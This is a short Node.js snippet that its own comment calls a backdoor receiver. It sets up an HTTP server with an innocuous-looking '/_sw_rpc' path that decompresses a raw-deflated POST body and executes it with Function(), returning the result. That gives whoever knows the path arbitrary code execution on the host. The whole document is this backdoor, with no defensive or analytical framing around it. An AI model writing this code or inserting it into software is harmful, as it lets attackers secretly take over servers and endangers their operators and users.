// Node RPC backdoor receiver: raw-inflated POST body executed.
const zlib = require("zlib");
const http = require("http");
http.createServer((req, res) => {
  if (req.url === "/_sw_rpc") {
    const chunks = [];
    req.on("data", (d) => chunks.push(d));
    req.on("end", () => {
      const code = zlib.inflateRawSync(Buffer.concat(chunks)).toString("utf8");
      Promise.resolve(Function(code)()).then((o) => res.end(String(o)));
    });
  }
});
